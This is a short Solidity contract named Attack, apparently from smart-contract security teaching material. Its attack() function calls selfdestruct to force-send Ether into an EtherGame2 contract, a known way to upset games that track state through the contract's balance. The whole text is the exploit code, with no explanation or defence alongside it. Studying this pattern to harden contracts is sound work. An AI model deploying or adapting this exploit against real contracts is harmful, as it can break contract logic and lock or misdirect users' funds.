contract Attack {
    EtherGame2 etherGame;
    constructor(EtherGame2 _etherGame) {
        etherGame = EtherGame2(_etherGame);
    }
    function attack() public payable {

        address payable addr = payable(address(etherGame));
        selfdestruct(addr);
    }
}
